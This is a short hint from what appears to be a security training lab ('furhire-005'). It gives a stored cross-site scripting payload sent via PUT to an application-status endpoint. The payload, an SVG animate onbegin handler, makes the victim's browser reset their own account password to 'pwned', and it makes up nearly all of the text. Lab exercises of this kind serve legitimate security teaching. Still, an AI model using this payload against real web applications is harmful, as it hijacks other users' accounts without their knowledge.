* Hint : **XSS** - Lab variant: `furhire-005`

  * Create recruiter account and create a job post
  * PUT /api/applications/1/status
  * Content-Type: application/json

```
{"status":"<svg><animate onbegin=fetch(`/api/profile/password`,{method:`PUT`,headers:{[`Content-Type`]:`application/json`},body:JSON.stringify({newPassword:`pwned`})}) attributeName=x dur=1s>"}

```
